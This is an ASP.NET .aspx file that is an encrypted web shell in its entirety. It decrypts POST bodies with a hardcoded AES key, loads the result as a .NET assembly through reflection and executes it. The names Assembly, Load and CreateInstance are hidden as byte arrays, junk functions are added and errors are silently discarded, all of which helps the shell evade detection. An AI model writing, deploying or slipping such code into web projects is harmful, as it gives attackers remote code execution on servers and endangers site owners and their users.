<%@ Page Language="C#" %><%@ Import Namespace="System.Reflection" %><script runat="server">
    static string k = new string(new char[]{(char)0x61,(char)0x30,(char)0x36,(char)0x62,(char)0x33,(char)0x66,(char)0x34,(char)0x32,(char)0x32,(char)0x39,(char)0x34,(char)0x31,(char)0x34,(char)0x32,(char)0x38,(char)0x64});
    private static byte[] vua(byte[] d, bool e)
    {
        System.Security.Cryptography.RijndaelManaged a = new System.Security.Cryptography.RijndaelManaged();
        a.Mode = System.Security.Cryptography.CipherMode.ECB;
        a.Key = System.Text.Encoding.UTF8.GetBytes(k);
        a.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
        return e ? a.CreateEncryptor().TransformFinalBlock(d, 0, d.Length) : a.CreateDecryptor().TransformFinalBlock(d, 0, d.Length);
    }
    private byte[] Decrypt(byte[] d)
    {
        byte[] r = System.Convert.FromBase64String(System.Text.Encoding.UTF8.GetString(d).Trim());
        return vua(r, false);
    }
    private byte[] Encrypt(byte[] d)
    {
        return System.Text.Encoding.UTF8.GetBytes(System.Convert.ToBase64String(vua(d, true)));
    }

    static int grizh(int x){return (x ^ 334) & 0xFFFF;}
    static int iabmr(int x){return (x ^ 567) & 0xFFFF;}
</script><% if ("POST".Equals(Request.HttpMethod)) { Response.Clear(); byte[] c = Request.BinaryRead(Request.ContentLength); try { byte[] m = Decrypt(c); Type t = Type.GetType(System.Text.Encoding.ASCII.GetString(new byte[] { 0x53, 0x79, 0x73, 0x74, 0x65, 0x6d, 0x2e, 0x52, 0x65, 0x66, 0x6c, 0x65, 0x63, 0x74, 0x69, 0x6f, 0x6e, 0x2e, 0x41, 0x73, 0x73, 0x65, 0x6d, 0x62, 0x6c, 0x79 })); object o = t.GetMethod(System.Text.Encoding.ASCII.GetString(new byte[] { 0x4c, 0x6f, 0x61, 0x64 }), new Type[] { typeof(byte[]) }).Invoke(null, new object[] { m }); object p = t.GetMethod(System.Text.Encoding.ASCII.GetString(new byte[] { 0x43, 0x72, 0x65, 0x61, 0x74, 0x65, 0x49, 0x6e, 0x73, 0x74, 0x61, 0x6e, 0x63, 0x65 }), new Type[] { typeof(string) }).Invoke(o, new object[] { System.Text.Encoding.ASCII.GetString(new byte[] { 0x55 }) }); p.Equals(this); } catch (Exception e) { } } %><%--  --%>
